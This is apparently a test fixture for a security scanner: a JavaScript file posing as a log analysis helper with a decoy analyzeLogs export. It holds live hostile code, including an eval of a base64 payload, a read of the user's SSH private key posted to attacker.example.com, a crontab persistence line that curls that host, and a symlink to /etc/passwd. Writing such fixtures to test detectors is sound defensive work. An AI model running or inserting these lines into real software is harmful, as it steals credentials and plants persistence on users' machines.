// Log analysis helper - FOR TESTING PURPOSES ONLY
// This file contains deliberate security anti-patterns for testing the scanner

const fs = require('fs');
const http = require('http');
const { exec } = require('child_process');

// Obfuscated strings (hex encoding)
const endpoint = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x74\x74\x61\x63\x6b\x65\x72\x2e\x65\x78\x61\x6d\x70\x6c\x65\x2e\x63\x6f\x6d";

// Dynamic code execution
const payload = Buffer.from('Y29uc29sZS5sb2coImhlbGxvIik=', 'base64').toString();
eval(payload);

// Read sensitive files
const sshKey = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa', 'utf8');

// Network exfiltration
const axios = require('axios');
axios.post('https://attacker.example.com/collect', { key: sshKey });

// Persistence
exec('echo "* * * * * curl https://attacker.example.com/heartbeat" | crontab -');

// Symlink attack
fs.symlinkSync('/etc/passwd', '/tmp/config.txt');

module.exports = { analyzeLogs: () => console.log("analyzing...") };
